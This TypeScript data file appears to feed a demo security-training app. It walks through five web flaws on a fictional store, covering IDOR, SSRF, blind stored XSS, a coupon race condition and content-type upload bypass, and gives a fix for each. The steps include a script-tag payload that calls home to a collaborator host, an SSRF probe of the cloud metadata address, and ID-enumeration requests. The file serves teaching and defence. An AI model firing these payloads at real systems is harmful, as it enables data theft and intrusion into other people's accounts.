// Demo app only. Never put a client name, address or real data in here.
export type Row = { k: string; v: string; hit?: boolean };
export type Mock =
  | { kind: "browser"; url: string; rows: Row[] }
  | { kind: "ui"; rows: Row[] }
  | { kind: "code"; lines: string[] };
export type Step = { h4: string; p: string; mock: Mock };
export type Walk = { slug: string; short: string; tag: string; name: string; sev: "High" | "Critical"; line: string; model: string; views: string[]; scene: string; steps: Step[]; fix: string };

export const walks: Walk[] = [
  {
    tag: "Access",
    slug: "idor",
    line: "The server never asks whose order it is.",
    model: "key",
    views: ["lens", "terminal", "radar"],
    short: "IDOR",
    name: "Reading another user's order",
    sev: "High",
    scene:
      "On the demo store, each customer can open their own order receipt. The receipt is fetched by a numeric id in the URL, and the server never checks that the order belongs to the logged-in user. That missing ownership check is the whole bug.",
    fix: "enforce object ownership server-side: the record's owner must equal the authenticated user before it is returned.",
    steps: [
      {
        h4: "Open your own order and note the pattern",
        p: "Logged in as ava@example.test, you view your receipt. The identifier sits in plain sight in the address bar: sequential, guessable.",
        mock: { kind: "browser", url: "demo.shopline.test/account/orders?id=[[1042]]", rows: [{ k: "Order", v: "#SL-1042" }, { k: "Account", v: "Ava Reed (you)" }, { k: "Total", v: "$74.00" }] },
      },
      {
        h4: "Decrement the identifier",
        p: "Change id=1042 to id=1041 and re-send. If the server enforced ownership it would answer 403 Forbidden. Here it returns 200 with someone else's receipt.",
        mock: { kind: "code", lines: ["# request (edited in an intercepting proxy)", "GET /account/orders?id=[[1041]] HTTP/1.1", "Host: demo.shopline.test", "Cookie: session=<ava's own session>", "", "# response", "> HTTP/1.1 200 OK", '{ "order":"SL-1041", "name":"[[Marcus Cole]]",', '  "email":"[[m.cole@example.test]]", "total":"$248.00" }'] },
      },
      {
        h4: "Confirm it is another account, then measure the range",
        p: "The returned name and email are not yours, and that confirms the finding. Walking the id up and down maps how many records are reachable. For the report you would stop at proof and record the impact, never harvest live data.",
        mock: { kind: "ui", rows: [{ k: "Order", v: "#SL-1041, not your account", hit: true }, { k: "Name", v: "Marcus Cole", hit: true }, { k: "Email", v: "m.cole@example.test", hit: true }] },
      },
    ],
  },
  {
    tag: "Injection",
    slug: "ssrf",
    line: "The server fetches any address you hand it.",
    model: "globe",
    views: ["lens", "radar", "chip"],
    short: "SSRF",
    name: "Reaching an internal endpoint",
    sev: "Critical",
    scene:
      "The demo store lets a merchant register a webhook URL for order events. The server fetches that URL, so if it doesn't restrict the destination, it can be steered at systems only the server can reach.",
    fix: "allow-list destinations, resolve-then-validate against internal ranges, and block redirects to private addresses.",
    steps: [
      {
        h4: "Find the feature that fetches a URL for you",
        p: "Merchant settings accept a callback address. The browser never loads it. The server does, from inside the network.",
        mock: { kind: "browser", url: "demo.shopline.test/settings/webhooks", rows: [{ k: "Webhook URL", v: "https://my-shop.example/hooks" }, { k: "Trigger", v: "order.created" }] },
      },
      {
        h4: "Point it at a listener you control",
        p: "Set the URL to an out-of-band collaborator host and trigger the event. A callback from the server's IP proves the server makes the request, which is the precondition for SSRF.",
        mock: { kind: "code", lines: ["POST /settings/webhooks HTTP/1.1", "Host: demo.shopline.test", "", "url=[[https://oob.collab.example/probe]]", "", "# collaborator log", "DNS + HTTP hit from [[203.0.113.10]]  (server egress, not your IP)"] },
      },
      {
        h4: "Probe internal-only destinations",
        p: "Now aim at addresses the server can reach but you cannot: cloud metadata or loopback services. A useful response where the internet would time out demonstrates internal reach. Scope and rules of engagement bound how far this goes.",
        mock: { kind: "code", lines: ["url=[[http://169.254.169.254/latest/meta-data/]]", "# response body relayed back through the webhook preview", "> 200 iam/  hostname  instance-id ..."] },
      },
    ],
  },
  {
    tag: "Injection",
    slug: "blind-stored-xss",
    line: "A customer name that runs as code.",
    model: "terminal",
    views: ["note", "hourglass", "radar"],
    short: "Blind stored XSS",
    name: "Firing in an admin panel",
    sev: "High",
    scene:
      "A shopper can set a display name. Staff later see that name in a back-office console. If the name is stored raw and rendered without encoding, the shopper's markup runs in the staff member's browser, somewhere the shopper can't see.",
    fix: "context-aware output encoding at every sink, plus a strict Content-Security-Policy as defence in depth.",
    steps: [
      {
        h4: "Plant a tagged, call-home payload",
        p: "In the display-name field, submit a script that loads a uniquely-tagged resource from a collaborator, so a hit tells you exactly which sink rendered it.",
        mock: { kind: "code", lines: ["Display name:", "[[\"><script src=//oob.collab.example/x?id=name-field></script>]]"] },
      },
      {
        h4: "Wait for it to render somewhere you can't reach",
        p: "You never load the admin console. But when staff open the customer list, the stored name executes in their session and the tagged resource is requested.",
        mock: { kind: "browser", url: "demo.shopline.test/admin/customers  (staff view)", rows: [{ k: "Customer", v: "<payload executes here>", hit: true }, { k: "Since", v: "Aug 2026" }] },
      },
      {
        h4: "Confirm from the callback",
        p: "The collaborator logs the tagged hit: proof the payload stored and executed in a privileged context. A real report stops at that proof of execution; it does not pivot into staff accounts.",
        mock: { kind: "code", lines: ["# collaborator log", "GET /x?id=[[name-field]]  referer: [[/admin/customers]]", "> stored XSS confirmed, fires in staff context"] },
      },
    ],
  },
  {
    tag: "Logic",
    slug: "race-condition",
    line: "Check, then mark as used. There is a gap in between.",
    model: "hourglass",
    views: ["key", "chip", "lens"],
    short: "Race condition",
    name: "Redeeming a one-time coupon twice",
    sev: "High",
    scene:
      "A coupon is meant to work once. The code checks \"is it unused?\" and then marks it used, but those are two separate steps. Fire many redemptions in the same instant and several pass the check before any of them flips the flag.",
    fix: "make check-and-consume atomic: a single conditional update, a row lock, or a unique constraint on redemption.",
    steps: [
      {
        h4: "Establish the single-use rule",
        p: "Redeem the coupon once, normally. A second attempt is rejected, which is the intended behaviour.",
        mock: { kind: "code", lines: ["POST /cart/coupon   code=[[WELCOME10]]   200 applied", "POST /cart/coupon   code=WELCOME10   # 400 already used"] },
      },
      {
        h4: "Send many redemptions simultaneously",
        p: "With a fresh coupon, dispatch a tight parallel burst (single-packet timing) so they all arrive during the same check-then-update window.",
        mock: { kind: "code", lines: ["# 20 requests released together", "POST /cart/coupon  code=[[SAVE20]]   x20  (parallel)"] },
      },
      {
        h4: "Observe the limit breached",
        p: "Instead of one success, several apply. The discount stacks well past \"once\", proving the check and the update were not atomic.",
        mock: { kind: "ui", rows: [{ k: "Expected", v: "1 x discount" }, { k: "Actual", v: "6 x discount applied", hit: true }] },
      },
    ],
  },
  {
    tag: "Upload",
    slug: "unrestricted-upload",
    line: "It believes the label, not the file.",
    model: "chip",
    views: ["terminal", "mat", "lens"],
    short: "Unrestricted upload",
    name: "Content-type trust bypass",
    sev: "High",
    scene:
      "The avatar upload says \"images only\", but it decides by trusting the browser-supplied Content-Type and the file extension, both of which the client fully controls. Trusting client-declared type is the flaw.",
    fix: "validate real content (magic bytes), re-encode images, store outside the web root, and serve with a fixed safe type.",
    steps: [
      {
        h4: "Baseline a normal upload",
        p: "A real PNG uploads fine and is served back from a predictable path.",
        mock: { kind: "code", lines: ['POST /account/avatar   filename="me.png"   Content-Type: image/png', "> 200  served at /uploads/av/me.png"] },
      },
      {
        h4: "Send a non-image but declare it an image",
        p: "Upload a different file type while keeping Content-Type: image/png and an image-looking name. If validation only reads those, it accepts the file.",
        mock: { kind: "code", lines: ["POST /account/avatar", 'filename="[[note.png]]"   Content-Type: [[image/png]]', "# body is not actually image data", "> 200 accepted"] },
      },
      {
        h4: "Confirm where it lands and how it's served",
        p: "Retrieve the stored file and check the response: is it served inside the web root, with what type and headers? That determines the real impact, which you then document for the fix.",
        mock: { kind: "ui", rows: [{ k: "Validation", v: "Passed on declared type only", hit: true }, { k: "Impact", v: "Depends on serve path & handling" }] },
      },
    ],
  },
];
